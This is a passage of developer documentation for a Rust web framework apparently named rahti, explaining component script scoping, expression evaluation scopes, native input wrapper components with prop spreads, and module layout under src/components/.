  `onclick={setSorts(window.tables.next(sorts, "name"))}`. A handler or a
  binding in markup is not compared as a function.

Markup is compared the same way. An element is a block once it holds a
handler and three client `{…}` expressions in all, its own and those of the
elements inside it; an input with its `value`, its `oninput` and the button
that submits it is one. A block written the same in two places, whatever
its spacing, is reported at its outermost element: `` the `<div>` block and
its 2 handlers are written the same in 2 places ``. A lone button with one
handler is not a block, markup with no handler is not compared, and a
component tag used in two places is never a copy.

`cargo rahti generate component <Name>` starts a component that already
passes the check; `--field` starts one that wraps a native input.

### One Script, Inside Its Block

A block has one scope, so it carries one `<script>` — a bare one, compiled
into the client registry; a `<script type="…">` data block or a
`<script src="…">` is not a component script and is not counted. The runtime
reads the first component script it meets inside a boundary and nothing else.
`html!` refuses the two shapes where that first script would be the wrong
one:

- **A second script in one block** — `RAHTI_SECOND_SCRIPT`. Merge the two,
  or give the second its own block: a `#[component]` whose root element
  holds it.
- **A script loose in a component's children** — `RAHTI_LOOSE_CHILD_SCRIPT`.
  Children with a script render one parent element (or a `<>…</>`
  fragment), and the script goes inside it. A page whose root is a layout
  component is the usual place this comes up:

```rust
// Refused: the `<script>` sits beside the `<div>`, so the children have two
// roots and no element of their own to belong to. In `<AppShell>`'s
// boundary the runtime would take it for AppShell's script, and the
// shell's own state — its menu, its handlers — would be gone.
html! {
    <AppShell active="inbox">
        <div class="flex flex-col">…</div>
        <script>r##"const [rows, setRows] = pp.state([]);"##</script>
    </AppShell>
}

// The page's block is the `<div>`, and its script is inside it.
html! {
    <AppShell active="inbox">
        <div class="flex flex-col">
            …
            <script>r##"const [rows, setRows] = pp.state([]);"##</script>
        </div>
    </AppShell>
}
```

The same holds when the `<script>` is the only child: it has no element to
belong to, and `html!` refuses it.

## Which Scope Evaluates an Expression

A client `{…}` is evaluated in one block's scope: the names that block's
`<script>` declares, and that block's `pp.props`. Where the expression is
written decides which block that is.

| Where the `{…}` is written | Scope that evaluates it | `pp.props` it reads |
| --- | --- | --- |
| A value on a component's own root element | refused at compile time; it would be the caller's | — |
| A handler or `pp-ref` on a component's own root | the component | the component's |
| An element below the root, in a component with a `<script>` | the component | the component's |
| An element below the root, in a component without a `<script>` and without a spread below the root | the component, which declares nothing | the component's |
| A `{…}` prop on a component tag, spread on that component's root with `@{..bindings}` | the caller | the caller's |
| A handler on a component tag, spread on the root of a component with a `<script>` | the caller: it is the function `pp.props.onclick`, and the root is given a call of it that the component owns | the caller's |
| A `{…}` prop on a component tag, spread **below** the root of a component without a `<script>` | the caller | the caller's |
| A `{…}` prop on a component tag, value or handler, spread **below** the root of a component with a `<script>`, as `@{..bindings}` | the caller: it is a prop, and the element is given `pp.props.name` | the caller's |
| The same spread written as anything but a plain name (`@{..pick(bindings)}`), or in a block whose root is not an element | a value is refused at render: it would be the component's, where the caller's names do not exist | — |
| Children written between component tags, without a `<script>` of their own | the block that wrote them | the writer's |
| Children that carry their own `<script>` | the children's own block | none |
| Children rooted in `<>…</>`, and `Html` built in Rust | the component that places them with `@{children}`. A name that component does not declare is reported in development as the page is rendered (`RAHTI_UNSCOPED_BINDING`) | that component's |
| A template with no `<script>`, written inside a server value of a block's own markup (`@{if … { html! { … } } …}`) | the block it is written in | that block's |
| A template with no `<script>` built on its own: in a `let`, in a function, or as the markup of a page or layout | the block that renders it: the writer's, or the component it was handed to when that component has a `<script>`. A name that block does not declare is reported in development as the page is rendered (`RAHTI_UNSCOPED_BINDING`), and so is every name it reads when no block with a `<script>` places it at all | that block's |

An expression is evaluated by the block that wrote it, as in React: what a
caller writes on a component's tag is evaluated in the caller's scope, and
the component is handed the result as a prop. A component never receives
its caller's names. The two refusals are the two places where an expression
would otherwise read the wrong block.

## Wrapping a Native Input

When the same input, label and handlers are about to be written a second
time, they become one `#[component]`. The component keeps the native
`<input>`, adds a label and behaviour of its own, and the caller drives it
with ordinary `{…}` props:

```rust
use crate::rahti::{Bindings, Html, component, html};

#[component]
pub fn DateField(label: &str, name: &str, bindings: Bindings) -> Html {
    html! {
        <label class="field" @{..bindings}>
            @{label}
            <input
                type="date"
                name=@{name}
                value={pp.props.value ?? ""}
                max={pp.props.max ?? ""}
                onchange={changed(event)}
                onfocus={setTouched(true)}
            />
            <small hidden={!touched}>"Pick a day"</small>
            <script>r##"
                /** @typedef {{ value?: string, max?: string, onChange?: (value: string) => void }} Props */
                const [touched, setTouched] = pp.state(false);

                function changed(event) {
                    pp.props.onChange?.(event.currentTarget.value);
                }
            "##</script>
        </label>
    }
}
```

```rust
html! {
    <form>
        <DateField label="From" name="from" value={from} max={to} on-change={setFrom} />
        <DateField label="To" name="to" value={to} on-change={setTo} />
        <script>r##"
            const [from, setFrom] = pp.state("");
            const [to, setTo] = pp.state("");
        "##</script>
    </form>
}
```

How each part travels:

- **Text the server knows** — `label`, `name`, `required` — is a Rust
  parameter, written with `@{…}`. A `bool` parameter on `required=@{required}`
  writes the attribute or leaves it out.
- **A value from the caller's state** — `value={from}`, `max={to}` — arrives
  in `bindings`, is spread on the root, and is read below it as
  `pp.props.value`. The inner `<input value={pp.props.value ?? ""}>` follows
  the caller's state on every render.
- **A change going back** is a callback prop, written in kebab-case and
  starting `on-`: `on-change={setFrom}` is `pp.props.onChange`, and the
  component calls it from its own handler. It is given a function — a name,
  or `on-close={() => setOpen(false)}` — never a call: `setOpen(false)`
  there runs as the tag renders (`RAHTI_PROP_CALLED`). `onchange={…}` on the tag is a
  prop too, the function `pp.props.onchange`: the root, where `bindings` is
  spread, calls it for whatever bubbles to it. Name a callback `on-change`
  when the component decides when to call it and with what, and write the
  native name when it is the element's own event passed through.
- **The component's own behaviour** — `touched`, `changed` — lives in its
  script and is written on the inner elements. Each instance has its own
  state.
- **Declare `Props`** so `pp.props` is typed and every tag is checked: a
  misspelled prop is `RAHTI_PROP_NOT_READ`, a missing required one
  `RAHTI_PROP_MISSING`.

### Passing everything to the input

A wrapper that adds nothing to what the caller says about the input spreads
`bindings` on the `<input>` itself, beside state and handlers of its own:

```rust
#[component]
pub fn DateInput(name: &str, required: bool, bindings: Bindings) -> Html {
    html! {
        <span class="date-input">
            <input
                type="date"
                name=@{name}
                required=@{required}
                @{..bindings}
                onclick={toggle(event)}
            />
            <script>r##"
                const open = pp.ref(false);

                /** @param {MouseEvent} event */
                function toggle(event) {
                    open.current = !open.current;
                }
            "##</script>
        </span>
    }
}
```

```rust
<DateInput name="from" value={from} onchange={setFrom(event.currentTarget.value)} />
```

`from` and `setFrom` are the caller's, and the caller's scope evaluates
them. The component is handed the results as props, the way a React
component is: `value` is `pp.props.value`, and the handler is the function
`pp.props.onchange`. The spread gives the input a read of each prop, so
what renders is the input the component would have written by hand:

```rust
<input
    value={pp.props.value}
    onchange={pp.props.onchange?.(event)}
    onclick={toggle(event)}
/>
```

The input follows the caller's state, and its change calls the caller's
handler with the caller's names. A function the component declares under
the same name is never the one called. A component that wants to act on
the same event writes its own handler after the spread and calls the
caller's from it:

```rust
<input @{..bindings} onchange={changed(event)} />
// in the script:
// function changed(event) { setTouched(true); pp.props.onchange?.(event); }
```

Everything on the tag is a prop of the component, so its script reads any
of them too: `pp.props.value`, a callback `on-change={…}` as
`pp.props.onChange`. A callback prop is the component's to call and is not
written on the element.

The props travel on the component's root as `pp-prop-*` attributes, which
`html!` writes and the runtime takes off the root when the page mounts; a
component in a `pp-for` row may keep a string, number or boolean prop under
that inert name. Write none of that by hand.

A prop and an attribute of the same name on the input are last-wins, as
every spread is: `<input type="text" @{..bindings} />` lets a caller's
`type={kind}` replace `text`, and `<input @{..bindings} type="text" />` does
not.

Two things are needed, and the render refuses a value spread without them,
naming this section:

- the spread is a plain name, `@{..bindings}`, which the root can read too;
- the block's root is an element. Children that carry their own `<script>`
  and a `<>…</>` root have no root to carry a prop.

A caller's `pp-ref={…}` is not a prop: spread `bindings` on the root to
bind the caller's ref to it. A component with no script and no state of its
own — a styled `<input>` and nothing else — spreads `bindings` wherever it
likes; it renders in its caller's scope.

`cargo rahti generate component DateField --field` writes this shape.

## Component Modules

Application component files live under `src/components/`. Nested directories
are supported. File and directory names must be valid, non-keyword Rust module
identifiers: do not start with a digit or use hyphens. Dotfiles and non-Rust
files are ignored. `rahti-build` regenerates module files, making a direct file
available as:

```rust
crate::components::<file>::<Component>
```

One file may export several components. A nested file is reached through its
full generated module path.

A component nothing renders is reported by `cargo check` as
`function … is never used`. Delete it, or mark one that is deliberately ahead
of its caller with `#[expect(dead_code, reason = "…")]`; see "Dead Code" in
`configuration-and-tooling.md`.

Components live in `src/components/`. That is the only directory the build
generates module files for. The scaffold's `globals.css` points Tailwind at
all of `src/`, so the classes of any Rust file under it are compiled; a
component imported from another crate is styled only when `globals.css`
names that crate's source in an `@source` line of its own.
